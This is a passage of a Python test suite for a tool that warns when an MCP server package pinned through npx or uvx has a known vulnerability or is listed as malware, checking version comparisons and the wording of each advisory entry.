            with self.subTest(version=version):
                self.assertEqual(self.said("uvx", f"late-flaw-mcp=={version}"), [])
        for version in ("0.6.1", "0.6.2", "2025.4.7", "2026.9.30", "2026.10.1", "2026.11.4", "2026.11.10",
                        "2026.11.11rc1"):
            with self.subTest(version=version):
                (text,) = self.said("uvx", f"late-flaw-mcp=={version}")
                self.assertIn(f"uvx late-flaw-mcp=={version} has a known vulnerability, fixed in 2026.11.11: a late "
                              "flaw (CVE-0000-0001; https://example.com/late). Update it to 2026.11.11 or later", text)

    def test_each_of_two_release_lines_has_its_own_fix(self):
        for version, fixed in (("0.14.0", "1.0.6"), ("1.0.5", "1.0.6"), ("1.0.6-rc.1", "1.0.6"), ("2.0.0", "2.16.0"),
                               ("2.15.0", "2.16.0"), ("2.15.9", "2.16.0"), ("2.16.0-rc.1", "2.16.0")):
            with self.subTest(version=version):
                (text,) = self.said("npx", "-y", f"two-lines-mcp@{version}")
                self.assertIn(f"has a known vulnerability, fixed in {fixed}: ", text)
                self.assertTrue(text.endswith(f"Update it to {fixed} or later"), text)
        for version in ("1.0.6", "1.0.7", "1.9.0", "2.0.0-rc.3", "2.16.0", "2.16.1", "3.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"two-lines-mcp@{version}"), [])

    def test_a_release_line_that_ended_without_the_fix_is_counted_to_its_last_version(self):
        for version in ("0.6.2", "1.0.0", "2.3.0", "2.3.9"):  # below the fix, as the registry numbers them
            with self.subTest(version=version):
                (text,) = self.said("npx", "-y", f"renumbered-mcp@{version}")
                self.assertIn("has a known vulnerability, fixed in 2.4.0: the new numbers (CVE-0000-0004;", text)
                # "2.4.0 or later" alone would name the dated releases, which are numbered above it
                self.assertTrue(text.endswith(
                    "https://example.com/new). Update it to 2.4.0 or later, but not to 2025.1.14 to 2026.8.31: those "
                    "releases are numbered above it and do not have the fix"), text)
        for version in ("2025.1.14", "2025.7.1", "2026.1.14", "2026.8.31", "2026.8.31+build.1"):
            with self.subTest(version=version):
                (text,) = self.said("npx", "-y", f"renumbered-mcp@{version}")
                self.assertEqual(text, f"npx renumbered-mcp@{version} has a known vulnerability, and its release "
                                       "line ended at 2026.8.31 without the fix, which is in 2.4.0: the dated releases "
                                       "(CVE-0000-0005; https://example.com/dated). Change it to 2.4.0, or to a later "
                                       "version numbered like that one")
        # the fixed release and those after it; a number below the dated line, and one after its last release
        for version in ("2.4.0", "2.5.0", "3.0.0", "2024.12.1", "2025.1.13", "2025.1.14-rc.1", "2026.8.32", "2026.9.1"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"renumbered-mcp@{version}"), [])

    def test_a_range_is_read_for_the_highest_version_it_allows(self):
        for spec in ("late-flaw-mcp<2026.11.11", "late-flaw-mcp<=2026.11.4", "late-flaw-mcp<=0.6.1",
                     "late-flaw-mcp~=2026.10.0", "late-flaw-mcp==2025.*"):
            with self.subTest(spec=spec):
                (text,) = self.said("uvx", spec)
                self.assertIn("can only fetch versions before 2026.11.11, and those from 0.6.1 on have a known "
                              "vulnerability: a late flaw (CVE-0000-0001; https://example.com/late). Allow 2026.11.11 "
                              "or later", text)
        for spec in ("late-flaw-mcp<0.6.1", "late-flaw-mcp<=0.6.0", "late-flaw-mcp==0.1.*", "late-flaw-mcp<=2026.11.11",
                     "late-flaw-mcp>=0.6.1", "late-flaw-mcp"):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("uvx", spec), [])
        for spec, fixed in (("two-lines-mcp@<1.0.6", "1.0.6"), ("two-lines-mcp@0.x", "1.0.6"),
                            ("two-lines-mcp@<=1.0.5", "1.0.6"), ("two-lines-mcp@~2.15.0", "2.16.0"),
                            ("two-lines-mcp@<2.16.0", "2.16.0"), ("two-lines-mcp@2.0.0 - 2.15.0", "2.16.0")):
            with self.subTest(spec=spec):
                (text,) = self.said("npx", "-y", spec)
                self.assertIn(f"can only fetch versions before {fixed}, ", text)
        # the first line's fix is within reach of these; so is the second line's
        for spec in ("two-lines-mcp@<2.0.0", "two-lines-mcp@^1.0.0", "two-lines-mcp@1.x", "two-lines-mcp@^2.0.0",
                     "two-lines-mcp@<=2.16.0", "two-lines-mcp@latest"):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("npx", "-y", spec), [])
        (text,) = self.said("npx", "-y", "renumbered-mcp@<2.4.0")
        self.assertIn("can only fetch versions before 2.4.0, which have a known vulnerability: the new numbers", text)
        self.assertTrue(text.endswith("Allow 2.4.0 or later, but not 2025.1.14 to 2026.8.31: those releases are "
                                      "numbered above it and do not have the fix"), text)

    def test_only_a_package_with_releases_numbered_above_its_fix_is_told_which_are_not_later(self):
        for words in (("uvx", "late-flaw-mcp==0.6.2"), ("npx", "-y", "two-lines-mcp@1.0.5"),
                      ("npx", "-y", "two-lines-mcp@2.15.0"), ("uvx", "late-flaw-mcp<2026.11.11"),
                      ("npx", "-y", "two-lines-mcp@<1.0.6")):
            with self.subTest(words=words):
                (text,) = self.said(*words)
                self.assertTrue(text.endswith(" or later"), text)

    def test_for_a_line_that_ended_without_the_fix_only_an_exact_version_is_matched(self):
        # Only the highest version of a range is known here, and one that reaches into the dated line may start
        # below it, where the newest release is: no range is read as that line's.
        for spec in ("renumbered-mcp@^2026.1.0", "renumbered-mcp@2026.x", "renumbered-mcp@<=2026.8.31",
                     "renumbered-mcp@>=2.0.0 <2026.1.0", "renumbered-mcp@2025.1.14 - 2026.8.31", "renumbered-mcp@*"):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("npx", "-y", spec), [])
                self.assertIsNotNone(launch.unpinned_spec(runner_package(["npx", "-y", spec])))  # still said to pin

    def test_a_version_with_too_many_digits_is_counted_once_and_long_ones_stay_quick(self):
        started = time.monotonic()
        for name in ("two-lines-mcp", "renumbered-mcp"):
            for version in ("9" * 19 + ".0.0", "9" * 400 + ".0.0"):
                with self.subTest(name=name, digits=len(version)):
                    (text,) = self.said("npx", "-y", f"{name}@{version}")  # not once for each entry of the package
                    self.assertIn("pins a version that could not be compared", text)
            for version in ("1." + "9" * 100_000 + ".0", "0.0.1" + "-x" * 100_000, "2026.8.31" + "+b" * 100_000):
                advisory_findings(runner_package(["npx", "-y", f"{name}@{version}"]))
        self.assertLess(time.monotonic() - started, support.time_limit(5))


class TheListAsItStands(unittest.TestCase):
    """The entries of advisories.py on the list's date (2026-12-04): each package just below and at its fixed
    version, and both release lines of the packages that have two. An updated entry changes its test here."""

    def said(self, *words):
        return [text for level, text in advisory_findings(runner_package(list(words))) if level == "warn"]

    def warned(self, runner, spec, fixed):
        (text,) = self.said(*runner, spec)
        self.assertIn(f"{runner[0]} {spec} has a known vulnerability, fixed in {fixed}: ", text)
        self.assertTrue(text.endswith(f"Update it to {fixed} or later"), text)
        return text

    def test_dated_versions_compare_as_numbers_and_not_as_text(self):
        for older, newer in (("2026.1.14", "2026.11.11"), ("2026.11.11", "2026.11.18"), ("2026.11.4", "2026.11.11"),
                             ("2026.9.30", "2026.10.1"), ("2026.8.31", "2026.10.10"), ("2025.12.18", "2026.1.14"),
                             ("0.6.2", "2025.1.14"), ("2.4.0", "2025.1.14"), ("2.16.0", "2026.8.31"),
                             ("2026.11.18", "2026.11.27"), ("2026.11.4", "2026.11.27"), ("2.2.2", "2025.8.4")):
            with self.subTest(older=older, newer=newer):
                self.assertIs(version_before(older, newer), True)
                self.assertIs(version_before(newer, older), False)
        self.assertIs(version_before("2026.11.27", "2026.11.27"), False)
        self.assertIs(version_before("2026.11.27rc1", "2026.11.27"), True)

    def test_no_entry_counts_its_fixed_version(self):
        for advisory in advisories.VULNERABLE:
            with self.subTest(name=advisory.name, fixed=advisory.fixed):
                self.assertEqual(advisory_findings(pinned(advisory.ecosystem, advisory.name, advisory.fixed)), [])

    def test_mcp_server_git_is_warned_about_below_2026_12_5(self):
        for version in ("0.6.2", "2025.1.14", "2025.12.18", "2026.1.14", "2026.10.28", "2026.11.4", "2026.11.11",
                        "2026.11.17", "2026.11.18", "2026.11.18.post1", "2026.11.26", "2026.11.27rc1",
                        "2026.11.27.dev1", "2026.11.27", "2026.11.27.post1", "2026.12.1", "2026.12.5rc1"):
            with self.subTest(version=version):
                text = self.warned(("uvx",), f"mcp-server-git=={version}", "2026.12.5")
                self.assertIn("(GHSA-3r4g-w7c3-fqrx, GHSA-crwj-9h86-9238, GHSA-jc92-w368-24f3; "
                              "https://github.com/modelcontextprotocol/servers/security/advisories)", text)
                self.assertIn("up to 2026.11.27 (GHSA-j4hr-p3xr-v32q) the hooks its .git/config defines run", text)
                # what only some of those versions have is in the sentence, with the versions
                self.assertIn("before 2026.11.27, where Git LFS is installed", text)
                self.assertIn("the ones from 2026.11.4 on have GHSA-wvv2-676g-r57j and GHSA-qf89-h82f-h5r5 too", text)
                self.assertIn("those before 2026.11.18 GHSA-87qg-cmw8-jc5m, ", text)
        for version in ("2026.12.5", "2026.12.5.post1", "2026.12.6", "2027.1.1"):
            with self.subTest(version=version):
                self.assertEqual(self.said("uvx", f"mcp-server-git=={version}"), [])
        (text,) = self.said("uvx", "mcp-server-git<=2026.11.27")  # the fix of the list before this one
        self.assertIn("can only fetch versions before 2026.12.5, which have a known vulnerability", text)

    def test_mcp_server_fetch_is_warned_about_below_2026_12_11(self):
        # The advisories of 2026-12-05 count every version below the fix, so those before 0.6.1 now too; the one
        # of 2026-12-11 counts 2026.12.5 as well.
        for version in ("0.1.0", "0.6.0", "0.6.1", "0.6.2", "2025.4.7", "2026.10.19", "2026.10.24", "2026.11.4",
                        "2026.11.10", "2026.11.11rc1", "2026.11.11", "2026.11.18", "2026.11.26", "2026.11.27rc1",
                        "2026.11.27", "2026.11.27.post1", "2026.12.1", "2026.12.5rc1", "2026.12.5",
                        "2026.12.5.post1", "2026.12.6", "2026.12.11rc1"):
            with self.subTest(version=version):
                text = self.warned(("uvx",), f"mcp-server-fetch=={version}", "2026.12.11")
                self.assertIn("(GHSA-hv7x-73r7-c6pf, GHSA-ggc4-rvqq-2xjh, GHSA-m4f6-xq5r-g74q; "
                              "https://github.com/modelcontextprotocol/servers/security/", text)
                self.assertIn("before 2026.11.27 (GHSA-f9hh-cmx9-2f23 before 2026.11.11, GHSA-g7v6-hfx3-8rv6 from "
                              "2026.10.10 on)", text)
        for version in ("2026.12.11", "2026.12.11.post1", "2026.12.12"):
            with self.subTest(version=version):
                self.assertEqual(self.said("uvx", f"mcp-server-fetch=={version}"), [])
        for spec in ("mcp-server-fetch<2026.12.11", "mcp-server-fetch<=2026.12.5", "mcp-server-fetch<=2026.11.27",
                     "mcp-server-fetch<0.6.1"):
            with self.subTest(spec=spec):
                (text,) = self.said("uvx", spec)
                self.assertIn("can only fetch versions before 2026.12.11, which have a known vulnerability", text)
        self.assertEqual(self.said("uvx", "mcp-server-fetch<=2026.12.11"), [])
        self.assertEqual(self.said("uvx", "mcp-server-fetch"), [])

    def test_server_memory_is_warned_about_below_2_2_3(self):
        name = "@modelcontextprotocol/server-memory"
        # The advisories of 2026-12-05 count every version below 2.2.3, the 0.x releases too.
        for version in ("0.6.2", "0.6.3", "1.0.0-rc.1", "1.0.0", "1.2.0", "2.0.0", "2.2.1", "2.2.2", "2.2.3-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"{name}@{version}", "2.2.3")
                self.assertIn("(GHSA-8qfg-5898-h84g, GHSA-72p8-6x4x-6673; "
                              "https://github.com/modelcontextprotocol/servers/security/", text)
                self.assertIn("from 1.0.0 up to 2.2.1 (GHSA-48j5-hj63-c82c)", text)
        # None of the releases numbered by date is counted.
        for version in ("2.2.3", "2.3.0", "3.0.0", "2025.8.4", "2026.8.31"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"{name}@{version}"), [])
        for spec in (f"{name}@<2.2.3", f"{name}@~2.1.0", f"{name}@1.x", f"{name}@<=1.0.0", f"{name}@<1.0.0",
                     f"{name}@0.x", f"{name}@<=2.2.2"):
            with self.subTest(spec=spec):
                (text,) = self.said("npx", "-y", spec)
                self.assertIn("can only fetch versions before 2.2.3, which have a known vulnerability", text)
                self.assertTrue(text.endswith("Allow 2.2.3 or later"), text)
        for spec in (f"{name}@^2.2.0", f"{name}@<=2.2.3", name):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("npx", "-y", spec), [])
        self.assertIsNone(typosquat_of(runner_package(["npx", "-y", name])))

    def test_mcp_remote_is_warned_about_from_0_0_5_up_to_0_1_16(self):
        for version in ("0.0.5", "0.0.22", "0.1.0", "0.1.15", "0.1.16-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"mcp-remote@{version}", "0.1.16")
                self.assertIn("(CVE-2025-6514; https://github.com/advisories/GHSA-6xpm-ggf7-wc3p)", text)
        for version in ("0.0.1", "0.0.4", "0.1.16", "0.1.17", "0.17.1"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"mcp-remote@{version}"), [])
        self.assertEqual(self.said("npx", "-y", "mcp-remote@<0.0.5"), [])
        self.assertEqual(len(self.said("npx", "-y", "mcp-remote@<=0.0.5")), 1)

    def test_mcp_remote_is_warned_about_from_0_8_0_up_to_0_16_6_for_its_device_code_sign_in(self):
        for version in ("0.8.0", "0.10.2", "0.14.3", "0.16.5", "0.16.6-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"mcp-remote@{version}", "0.16.6")
                self.assertIn("(CVE-2026-108716, GHSA-jrvg-vw6c-rp59; "
                              "https://github.com/advisories/GHSA-jrvg-vw6c-rp59)", text)
                self.assertIn("the advisory names 0.8.0 through 0.14.3, and the fix shipped in 0.16.6", text)
        for version in ("0.1.16", "0.7.9", "0.8.0-rc.1", "0.16.6", "0.16.7", "0.17.1"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"mcp-remote@{version}"), [])
        (text,) = self.said("npx", "-y", "mcp-remote@<0.16.6")
        self.assertIn("can only fetch versions before 0.16.6, and those from 0.8.0 on have a known", text)
        self.assertEqual(self.said("npx", "-y", "mcp-remote@<0.8.0"), [])

    def test_the_inspector_has_a_fix_in_each_of_its_two_lines(self):
        name = "@modelcontextprotocol/inspector"
        for version in ("0.13.0", "0.14.0", "0.14.1", "0.16.6", "0.22.0", "1.0.0", "1.0.2", "1.0.5", "1.0.6",
                        "1.0.7-rc.1", "1.0.7", "1.0.8-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"{name}@{version}", "1.0.8")
                self.assertIn("(GHSA-v2gx-m79c-pvxj up to 1.0.6, GHSA-2mr9-588x-f57x from 0.10.2; "
                              "https://github.com/modelcontextprotocol/inspector/security/", text)
                self.assertIn("before 1.0.6 such a server can also crash it with an endless event stream "
                              "(GHSA-3xgv-mvj6-g78r)", text)
                self.assertIn("(GHSA-v2hc-926m-x3hr)", text)
                self.assertIn("of the 2.x releases only 2.18.0 and later have them", text)
        for version in ("2.0.0-rc.1", "2.0.0", "2.6.0", "2.11.0", "2.14.0", "2.15.0", "2.16.0", "2.16.1", "2.17.0",
                        "2.17.1", "2.18.0-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"{name}@{version}", "2.18.0")
                self.assertIn("(GHSA-2mr9-588x-f57x; https://github.com/modelcontextprotocol/inspector/security/", text)
                self.assertIn("(GHSA-9w48-x22j-rrm7 up to 2.14.0, GHSA-3xgv-mvj6-g78r from 2.7.0 to 2.15.0)", text)
        for version in ("1.0.8", "1.0.9", "1.1.0", "1.9.9", "2.18.0", "2.18.1", "3.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"{name}@{version}"), [])
        # A range within one line is judged by that line's fix.
        for spec in (f"{name}@<=1.0.5", f"{name}@<=1.0.7", f"{name}@<1.0.8", f"{name}@0.x"):
            with self.subTest(spec=spec):
                (text,) = self.said("npx", spec)
                self.assertIn("can only fetch versions before 1.0.8, which have a known vulnerability", text)
        for spec in (f"{name}@~2.16.0", f"{name}@~2.17.0", f"{name}@<2.18.0"):
            with self.subTest(spec=spec):
                (text,) = self.said("npx", spec)
                self.assertIn("can only fetch versions before 2.18.0, and those from 2.0.0-rc.1 on have a known "
                              "vulnerability", text)
        for spec in (f"{name}@^1.0.0", f"{name}@<2.0.0", f"{name}@^2.0.0", f"{name}@<=2.18.0", name):
            with self.subTest(spec=spec):
                self.assertEqual(self.said("npx", spec), [])

    def test_the_npm_reference_servers_went_back_to_semantic_versions(self):
        # 2.4.2 and 2.4.1 were released after every dated version (2025.x, 2026.x), and are numbered below them.
        for name, fixed, first_dated, summary in (
            ("@modelcontextprotocol/server-filesystem", "2.4.2", "2025.1.14", "outside the allowed folders"),
            ("@modelcontextprotocol/server-everything", "2.4.1", "2025.9.24", "the server's environment variables"),
        ):
            for version in ("0.6.2", "1.0.0", "2.0.0", "2.0.1", "2.3.0", "2.4.0"):
                with self.subTest(name=name, version=version):
                    (text,) = self.said("npx", "-y", f"{name}@{version}")
                    self.assertIn(f"npx {name}@{version} has a known vulnerability, fixed in {fixed}: ", text)
                    self.assertIn(summary, text)
                    self.assertTrue(text.endswith(
                        f"Update it to {fixed} or later, but not to {first_dated} to 2026.8.31: those releases are "
                        "numbered above it and do not have the fix"), text)
            for version in (first_dated, "2025.11.25", "2026.1.14", "2026.7.4", "2026.8.31"):
                with self.subTest(name=name, version=version):
                    (text,) = self.said("npx", "-y", f"{name}@{version}")
                    self.assertIn(f"npx {name}@{version} has a known vulnerability, and its release line ended at "
                                  f"2026.8.31 without the fix, which is in {fixed}: ", text)
                    self.assertIn(f"went back to semantic versions at 1.0.0, so {fixed} is the newer release", text)
                    self.assertIn("https://github.com/modelcontextprotocol/servers/security/advisories). Change it to "
                                  f"{fixed}, or to a later version numbered like that one", text)
                    self.assertNotIn("or later", text)
            for version in (fixed, "2.5.0", "3.0.0", "2026.9.1"):
                with self.subTest(name=name, version=version):
                    self.assertEqual(self.said("npx", "-y", f"{name}@{version}"), [])
            self.assertEqual(self.said("npx", "-y", name), [])  # the newest release has the fix
            self.assertEqual(len(self.said("npx", "-y", f"{name}@<{fixed}")), 1)
            # A range is not read as the dated line's: it is only said to be no exact version.
            self.assertEqual(self.said("npx", "-y", f"{name}@^2026.1.0"), [])
            self.assertIsNotNone(launch.unpinned_spec(runner_package(["npx", "-y", f"{name}@^2026.1.0"])))
        # The dated releases of the two servers begin to be counted at different versions.
        self.assertEqual(len(self.said("npx", "@modelcontextprotocol/server-filesystem@2025.7.1")), 1)
        self.assertEqual(self.said("npx", "@modelcontextprotocol/server-everything@2025.9.12"), [])

    def test_two_packages_that_are_malware_in_every_version_fail_whatever_is_pinned(self):
        for name, ghsa in (("mem0-mcp-server", "GHSA-9hvg-j8mj-55xr"), ("mcp-server-github", "GHSA-95pj-hrh5-27gq")):
            for spec in (name, f"{name}@0.0.0", f"{name}@0.0.1", f"{name}@0.0.2", f"{name}@99.0.0", f"{name}@^1.0.0"):
                with self.subTest(spec=spec):
                    (found,) = advisory_findings(runner_package(["npx", "-y", spec]))
                    self.assertEqual(found[0], "fail")
                    self.assertIn(f"({ghsa}; https://github.com/advisories/{ghsa})", found[1])
                    self.assertIn("should be considered fully compromised", found[1])
        self.assertEqual(advisory_findings(runner_package(["uvx", "mcp-server-github"])), [])  # npm's, not PyPI's

    def test_the_inspector_server_is_warned_about_below_1_0_8(self):
        name = "@modelcontextprotocol/inspector-server"
        for version in ("0.1.0", "0.20.0", "1.0.0", "1.0.4", "1.0.6", "1.0.7-rc.1", "1.0.7", "1.0.8-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"{name}@{version}", "1.0.8")
                self.assertIn("(GHSA-v2gx-m79c-pvxj up to 1.0.6, GHSA-v2hc-926m-x3hr from 0.20.0; "
                              "https://github.com/modelcontextprotocol/inspector/security/", text)
                self.assertIn("up to 1.0.4 that guard also lets some cloud metadata addresses through "
                              "(GHSA-fvg8-f358-w2c8)", text)
        for version in ("1.0.8", "1.0.9", "2.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"{name}@{version}"), [])
        self.assertIsNone(typosquat_of(runner_package(["npx", "-y", name])))  # a popular name of its own

    def test_the_inspector_s_command_line_is_warned_about_from_0_10_2_below_1_0_8(self):
        name = "@modelcontextprotocol/inspector-cli"
        for version in ("0.10.2", "0.17.0", "1.0.0", "1.0.7", "1.0.8-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"{name}@{version}", "1.0.8")
                self.assertIn("(GHSA-2mr9-588x-f57x; https://github.com/modelcontextprotocol/inspector/security/", text)
                self.assertIn("control characters a server sends to your terminal", text)
        for version in ("0.10.1", "1.0.8", "1.1.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"{name}@{version}"), [])
        self.assertIsNone(typosquat_of(runner_package(["npx", "-y", name])))

    def test_the_inspector_s_summaries_name_the_advisories_of_november(self):
        older = self.said("npx", "-y", "@modelcontextprotocol/inspector@1.0.0")[0]
        newer = self.said("npx", "-y", "@modelcontextprotocol/inspector@2.10.0")[0]
        for ghsa in ("GHSA-fvg8-f358-w2c8", "GHSA-2fw8-7jmw-r937"):
            self.assertIn(ghsa, older)
        for ghsa in ("GHSA-5572-x678-xmv8", "GHSA-fvg8-f358-w2c8", "GHSA-pp85-586h-2m95", "GHSA-h9j8-vj8g-v3gg",
                     "GHSA-rwv7-mh2c-ff2p", "GHSA-2fw8-7jmw-r937", "GHSA-v2gx-m79c-pvxj"):
            self.assertIn(ghsa, newer)
        git = self.said("uvx", "mcp-server-git==2026.11.11")[0]
        self.assertIn("those from 2026.11.4 to before 2026.11.18 GHSA-h2g3-rwxm-xfm3 and GHSA-9vjp-x34c-xg6v", git)

    def test_chrome_devtools_mcp_is_warned_about_from_0_20_0_up_to_1_7_0(self):
        for version in ("0.20.0", "0.24.0", "1.0.1", "1.1.0", "1.2.0", "1.4.0", "1.5.0", "1.6.0", "1.7.0-rc.1"):
            with self.subTest(version=version):
                text = self.warned(("npx", "-y"), f"chrome-devtools-mcp@{version}", "1.7.0")
                self.assertIn("(CVE-2026-53765 (GHSA-3pvj-jv98-qhjq) up to 1.0.1, GHSA-f843-mx7w-9v6r from 0.24.0 to "
                              "1.6.0; https://github.com/ChromeDevTools/chrome-devtools-mcp/security/advisories)", text)
        for version in ("0.1.0", "0.19.9", "0.20.0-rc.1", "1.7.0", "1.7.1", "2.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", "-y", f"chrome-devtools-mcp@{version}"), [])

    def test_playwright_s_server_is_warned_about_below_0_0_40(self):
        for version in ("0.0.1", "0.0.39", "0.0.40-alpha.1"):
            with self.subTest(version=version):
                text = self.warned(("npx",), f"@playwright/mcp@{version}", "0.0.40")
                self.assertIn("(CVE-2025-9611, GHSA-6fg3-hvw7-2fwq; https://github.com/advisories/GHSA-6fg3-hvw7-2fwq)",
                              text)
        for version in ("0.0.40", "0.0.41", "1.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("npx", f"@playwright/mcp@{version}"), [])

    def test_fastmcp_is_warned_about_below_4_2_7_as_its_3_x_line_has_no_fix_for_every_advisory(self):
        # GHSA-78c8-3jhx-5mg7 counts 2.13.0 to 4.2.3 and has a fix in 4.2.4 only: no 3.x release is clear of it.
        for version in ("2.0.0", "2.13.0", "3.0.0", "3.1.9", "3.2.0", "3.4.9", "3.4.10", "3.4.13", "3.5.0", "4.0.0a1",
                        "4.0.0", "4.1.2", "4.2.0", "4.2.4", "4.2.6", "4.2.7rc1"):
            with self.subTest(version=version):
                text = self.warned(("uvx",), f"fastmcp=={version}", "4.2.7")
                self.assertIn("(CVE-2026-32871 (GHSA-vv7q-7jx5-f767) before 3.2.0, GHSA-78c8-3jhx-5mg7 from 2.13.0 to "
                              "4.2.3, GHSA-53cj-f5h2-r9x2 from 4.0.0; "
                              "https://github.com/PrefectHQ/fastmcp/security/advisories)", text)
                self.assertIn("no 3.x release has the fix", text)
        for version in ("4.2.7", "4.2.8", "4.3.0", "5.0.0"):
            with self.subTest(version=version):
                self.assertEqual(self.said("uvx", f"fastmcp=={version}"), [])

    def test_the_servers_of_the_advisories_of_late_november_and_december_2026(self):
        for runner, name, introduced, last, fixed, ghsa in (
            (("npx", "-y"), "mcp-fetch-server", None, "1.1.2", "1.2.0", "GHSA-fpff-ph4c-32c8 up to 1.1.2"),
            (("uvx",), "mcp-proxy", "0.3.0", "0.13.2", "0.13.3", "GHSA-8grc-q47q-7v3r"),
            (("npx", "-y"), "n8n-mcp", None, "2.101.0", "2.101.1", "GHSA-gwj8-fp64-q94q, GHSA-68rj-xv59-f2ch"),
            (("uvx",), "awslabs.aws-healthomics-mcp-server", "0.0.9", "0.1.9", "0.1.10",
             "CVE-2026-142134 (GHSA-4h8f-6284-fpxp, GHSA-vwq6-4j3w-7rgx)"),
            (("npx", "-y"), "mcp-ssh-manager", None, "4.4.6", "4.4.7", "GHSA-w6p4-h278-pj6q from 4.3.4 to 4.4.6"),
        ):
            pin = "==" if runner == ("uvx",) else "@"
            for version in (introduced or "0.0.1", last):
                with self.subTest(name=name, version=version):
                    text = self.warned(runner, f"{name}{pin}{version}", fixed)
                    self.assertIn(ghsa, text)
            earlier = [] if introduced is None else ["0.0.1"]
            for version in (*earlier, fixed):
                with self.subTest(name=name, version=version):
                    self.assertEqual(self.said(*runner, f"{name}{pin}{version}"), [])
        # mcp-proxy's stdio client mode is not affected by its server-mode advisory, and the warning says so
        (text,) = self.said("uvx", "mcp-proxy==0.12.0")
        self.assertIn("its stdio-to-remote client mode is not affected by that one", text)
        # the PyPI name is compared as the index compares it
        self.assertEqual(len(self.said("uvx", "awslabs-aws-healthomics-mcp-server==0.1.0")), 1)

    def test_the_servers_of_the_advisories_of_2026_12_09(self):
        # CircleCI's five advisories count every version up to 0.19.1 between them; context-mode's two (unreviewed,
        # no package in GitHub's database) count those before 2.0.0; mcp-atlassian's three count 0.24.8 too.
        for runner, name, last, fixed, ids in (
            (("npx", "-y"), "@circleci/mcp-server-circleci", "0.19.1", "0.19.2",
             "CVE-2026-95858 (GHSA-xv5j-cwgj-22r4) from 0.16.1 to 0.19.1"),
            (("npx", "-y"), "context-mode", "1.0.169", "2.0.0",
             "CVE-2026-147799 (GHSA-pwgv-w335-7m86), CVE-2026-147795 (GHSA-h64w-fwc4-h8x6)"),
            (("uvx",), "mcp-atlassian", "0.24.8", "0.24.9", "GHSA-v86x-v63q-987r"),
        ):
            pin = "==" if runner == ("uvx",) else "@"
            for version in ("0.0.1", last):
                with self.subTest(name=name, version=version):
                    self.assertIn(ids, self.warned(runner, f"{name}{pin}{version}", fixed))
            for version in (fixed, "9.0.0"):
                with self.subTest(name=name, version=version):
                    self.assertEqual(self.said(*runner, f"{name}{pin}{version}"), [])
        circleci = self.said("npx", "-y", "@circleci/mcp-server-circleci@0.16.1")[0]
        for said in ("CVE-2026-95856 (GHSA-m9x7-h9px-p447) before 0.16.1", "GHSA-4pxc-9x5p-39fc",
                     "under stdio", "deprecated"):  # the fix of 0.16.1 covers the HTTP mode only: stdio is not safe
            self.assertIn(said, circleci)
        self.assertIn("CONTEXT_MODE_SECURITY_BUNDLE_PATH", self.said("npx", "context-mode@1.0.169")[0])
        atlassian = self.said("uvx", "mcp-atlassian==0.24.8")[0]
        for said in ("GHSA-m2p2-rqh6-2xpx", "CVE-2026-149066", "GHSA-7cp7-gqfv-hg7x", "GHSA-pxv4-r367-pv88",
                     "READ_ONLY_MODE"):
            self.assertIn(said, atlassian)
        # Ids only: the fastmcp and HealthOmics entries already counted these versions.
        fastmcp = self.said("uvx", "fastmcp==4.2.0")[0]
        self.assertIn("GHSA-39hv-x76v-j25m", fastmcp)
        self.assertIn("GHSA-p3jh-m45x-q6fj", fastmcp)
        self.assertIn("GHSA-vwq6-4j3w-7rgx", self.said("uvx", "awslabs.aws-healthomics-mcp-server==0.1.9")[0])

    def test_an_advisory_of_another_project_with_a_taken_npm_name_is_not_listed(self):
        # CVE-2026-147531 is about amafjarkasi's electron-mcp-server; the npm name is another project's.
        self.assertIn("CVE-2026-147531", advisories.__doc__)
        self.assertNotIn("electron-mcp-server", [entry.name for entry in advisories.VULNERABLE])
        self.assertEqual(self.said("npx", "-y", "electron-mcp-server@1.5.1"), [])

    def test_mcp_remote_s_server_side_request_forgery_is_named_as_known_and_not_listed(self):
        # CVE-2026-51994 has no fixed version anywhere, so no entry can say what to update to.
        self.assertIn("CVE-2026-51994", advisories.__doc__)
        self.assertNotIn("CVE-2026-51994", " ".join(entry.ids for entry in advisories.VULNERABLE))
        self.assertEqual(self.said("npx", "-y", "mcp-remote@0.17.1"), [])

    def test_the_malware_entry_names_a_page_that_says_so(self):
        (found,) = advisory_findings(runner_package(["npx", "-y", "postmark-mcp@1.0.16"]))
        self.assertEqual(found[0], "fail")
        self.assertIn("(MAL-2025-47604, the postmark-mcp backdoor of September 2025; "
                      "https://postmarkapp.com/blog/information-regarding-malicious-postmark-mcp-package)", found[1])


class WhatAServerPinHolds(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.folder = Path(self.tmp.name).resolve()

    def test_a_script_is_pinned_by_its_sha256(self):
        script = self.folder / "server.js"
        script.write_bytes(b"console.log(1)")
        identity = launch_identity("C:/nodejs/node.exe", ["node", "--no-warnings", "server.js"], cwd=str(self.folder))
        self.assertEqual(identity["script"], str(script))
        self.assertEqual(identity["script_sha256"], hashlib.sha256(b"console.log(1)").hexdigest())
        self.assertIsNone(identity["package"])
        self.assertEqual(identity["executable"], os.path.abspath("C:/nodejs/node.exe"))

    def test_a_runner_is_pinned_by_its_package_and_a_program_by_its_own_file(self):
